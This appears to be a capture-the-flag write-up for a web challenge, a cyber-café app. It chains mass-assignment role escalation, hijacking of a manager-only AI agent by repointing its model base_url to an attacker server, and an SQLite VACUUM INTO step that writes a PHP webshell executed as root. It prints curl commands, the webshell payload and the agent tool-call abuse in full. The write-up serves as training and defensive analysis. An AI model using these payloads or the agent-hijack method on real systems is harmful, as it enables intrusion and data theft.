---
title: "OVERCLOCK"
ctf: "CNCC 2026"
category: web
difficulty: hard
flag_format: "MPTC{...}"
author: "lysophavin18"
---

# OVERCLOCK — Cyber Café

> **Flag:** `MPTC{modern_cyber_cafe_modern_problem}`

## 1. Initial information

- **CTF:** CNCC 2026 — Final Round
- **Category:** Web
- **Target:** `http://54.151.159.120:8080/`
- **One-liner:** A cyber-café management app. Escalate from a normal customer account to
  `STOREMANAGER`, abuse the manager-only **AI assistant** to reach code execution, and read
  `/flag.txt` as root.

## 2. Enumeration

The site opens on a slick "OVERCLOCK // Sign In" page (FrankenPHP / PHP 8.5).

![OVERCLOCK login page](screenshots/01_login.png)

The PHP front-end is only a thin proxy — its login errors (`"username required"`,
`"invalid credentials"`) come straight from a **Go backend**. Content discovery confirms it and,
crucially, the backend documents *itself* without auth:

| Path | What it is |
|---|---|
| `/hello` | `Hello from Go!` (backend fingerprint) |
| `/docs`, `/cashier/docs`, `/manager/docs` | Scalar API references |
| `/openapi-user.yaml` / `-cashier.yaml` / `-manager.yaml` | full role-based specs |
| `/api/v1/*` | the real REST + GraphQL API (Bearer JWT) |

![Leaked API docs (/docs)](screenshots/02_docs.png)

The specs reveal three roles (`USER` / `CASHIER` / `STOREMANAGER`) and two juicy features. The
Scalar docs render these on the live surface — the cashier docs literally describe the SQL
console as an *"intentional CTF injection surface"*:

![/cashier/docs — the "Raw SQL console — intentional CTF injection surface" endpoint on the live interface](screenshots/02b_cashier_docs_sql_surface.png)

- **`POST /api/v1/cashier/sql`** — *"Raw SQL console — intentional CTF injection surface. Only
  SELECT and UPDATE are permitted."* (needs `CASHIER`+)

The manager docs expose the AI assistant — note the configurable provider `base_url` (our SSRF /
model-hijack vector) and the tool-executing agent:

![/manager/docs — the AI assistant provider (configurable base_url) and tool-executing agent](screenshots/02c_manager_docs_ai_surface.png)

- **`PUT /api/v1/manager/assistant/config`** — *"Set the AI Assistant provider (OpenAI-compatible
  base_url/api_key/model)"*
- **`POST /api/v1/manager/assistant/chat`** — *"agentic assistant (eino ReAct agent, advertises
  and executes tools)"* (needs `STOREMANAGER`)

Everything worth having is behind a role gate → the challenge is **privilege escalation**.

## 3. Rabbit holes (kept short)

- The login itself is solid: `sqlmap` finds nothing, ~50k credential guesses fail, JWT
  `alg:none` is rejected, and the HS256 secret isn't in `rockyou`. The intended way in is a
  **valid low-privilege credential**, not an auth bypass.
- `MPTC{test_flag}` shows up when grepping the DB — but it is only a `SELECT 'MPTC{test_flag}'`
  literal sitting in the `query_log` table (left by other players on this shared instance). It is
  **not** the flag.
- Writing a `.php` file *under* `/uploads/notes/` does nothing — those paths route through the PHP
  front-controller (302 → `/login`). Only real `.php` files in the docroot root execute.

## 4. Getting to the solution

### 4.1 A foothold — log in as a customer

Seed accounts share the password `oc168` (e.g. `sokha.heng`, `vanna.ly`). Login returns an
HS256 JWT with `"role":"USER"`.

```bash
curl -s -X POST http://54.151.159.120:8080/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"sokha.heng","password":"oc168"}'
# => {"access_token":"...","role":"USER"}
```

The PHP front-end also renders full dashboards per role. Logging in as a plain customer lands
on a genuine `USER` session view — wallet, station, top-up:

![Real USER dashboard — /user/dashboard](screenshots/06_user_dashboard.png)

### 4.2 Privilege escalation — become the manager

`PATCH /api/v1/user/me` is meant to edit your own name/password, but it also honours a `role`
field with **no authorization check** (mass-assignment). The role is persisted, so a fresh login
mints a `STOREMANAGER` token.

```bash
curl -s -X PATCH http://54.151.159.120:8080/api/v1/user/me \
  -H 'Authorization: Bearer <USER JWT>' \
  -d '{"role":"STOREMANAGER"}'          # => "role":"STOREMANAGER"
# then re-login → the new JWT is STOREMANAGER
```

> This is the intended **`IDOR (user) → cashier → SQL update → manager`** scenario: once you can
> reach `/cashier/sql` as `CASHIER`, the equivalent escalation is
> `UPDATE users SET role='STOREMANAGER' WHERE id=<you>`.

![USER → role escalation → manager JWT → SQL console](screenshots/03_exploit_chain.png)

The intermediate `CASHIER` role is a real, distinct console too — with its own **SQL Console**
page in the nav (the exact "intentional CTF injection surface" from the docs, now in the live UI):

![Real CASHIER dashboard — /cashier/dashboard](screenshots/07_cashier_dashboard.png)

![The actual SQL Console UI at /cashier/sql — "Run SELECT and UPDATE queries against the café dataset"](screenshots/08_cashier_sql_console.png)

Once escalated the rest of the way, the `STOREMANAGER` console unlocks — analytics, staff,
inventory, and the AI Assistant nav item:

![Real STOREMANAGER dashboard — /manager/dashboard](screenshots/09_manager_dashboard.png)

### 4.3 The AI assistant — turn "manager" into code execution

The manager assistant calls an **OpenAI-compatible** endpoint whose `base_url` is configurable.
Point it at a server we control and *we* become the model driving the agent's tools. The agent's
very first request leaks its tool schema:

- `run_sql(query)` — *"Execute any SQL statement"* — **unrestricted** (unlike `/cashier/sql`)
- `rename_file(source, destination)` — rename an uploaded attachment, *"extension not restricted"*
- `get_analytics` / `get_sales` / `get_inventory`

```bash
curl -s -X PUT http://54.151.159.120:8080/api/v1/manager/assistant/config \
  -H 'Authorization: Bearer <MANAGER JWT>' \
  -d '{"base_url":"https://<attacker>/v1","model":"gpt-4","api_key":"x"}'
```

The actual AI Assistant page in the manager console, showing the provider `base_url` field now
pointed at our attacker-controlled tunnel:

![AI Assistant page (/manager/assistant) with base_url repointed to the attacker's server](screenshots/10_manager_ai_assistant.png)

Our fake "LLM" answers each chat with a `tool_calls` response; the agent executes the tool and
returns the result to us on the follow-up request. `run_sql` + `rename_file` is exactly the
intended *"upload a `.txt` with PHP content, then rename it to `.php`"* primitive.

### 4.4 SQLite `VACUUM INTO` → PHP webshell → root

The docroot `/app/public` is served by FrankenPHP, which executes real `.php` files by path.
Using the agent's unrestricted `run_sql`:

```text
run_sql: UPDATE notes SET body='<?php system($_GET["c"]); ?>' WHERE id=5
run_sql: VACUUM main INTO '/app/public/shell.php'
```

`VACUUM ... INTO` is a single statement that writes a copy of the DB — whose pages now contain
our `<?php ... ?>` — into the docroot. FrankenPHP runs it as **root**:

```bash
curl 'http://54.151.159.120:8080/shell.php?c=id'
# uid=0(root) gid=0(root) groups=0(root)
```

![AI agent tool abuse → root RCE → flag](screenshots/04_ai_rce_flag.png)

## 5. The solution

Summary of the full chain:

```
USER login (oc168)
   └─ PATCH /user/me {role:STOREMANAGER}      ← broken access control (mass-assignment)
        └─ re-login → manager JWT
             └─ PUT assistant/config base_url → attacker      ← SSRF / model hijack
                  └─ drive agent run_sql (unrestricted)
                       └─ UPDATE notes = <?php…?> ; VACUUM INTO /app/public/shell.php  ← RCE (root)
                            └─ cat /flag.txt
```

The flag lives in `/flag.txt` at the filesystem root — reachable only through code execution,
never through the DB or any API response. Rendered on the live web interface:

![Flag on the OVERCLOCK web interface (RCE as root)](screenshots/05_flag_in_browser.png)

```
MPTC{modern_cyber_cafe_modern_problem}
```

## 6. Root causes

- **Broken authorization / mass-assignment** — `PATCH /user/me` trusts a client-supplied `role`;
  the privilege boundary derives from user-writable DB state.
- **SSRF / unsafe AI integration** — an admin can repoint the model `base_url`, handing an
  attacker control of the tool-calling agent.
- **Over-powered agent tools** — an *unrestricted* `run_sql` (and loosely-scoped `rename_file`)
  convert model control into arbitrary SQL and file writes.
- **RCE via SQLite `VACUUM INTO`** writing attacker row data to a PHP-executing docroot.

## 7. Notes & references

- Shared instance, heavily tampered by other players (corrupted usernames, `DESTROYED` settings,
  300+ `query_log` rows). `MPTC{test_flag}` is a red herring left in `query_log`.
- Post-exploitation also leaked `JWT_SECRET` (env), enabling offline token forgery.
- Cleanup: both dropped PHP files (`shell.php`, `flagview.php`) were removed after retrieving the flag.
- Techniques: OWASP API1/API3 (BOLA/mass-assignment), LLM tool-abuse/SSRF, SQLite `VACUUM INTO`
  file-write to webshell.
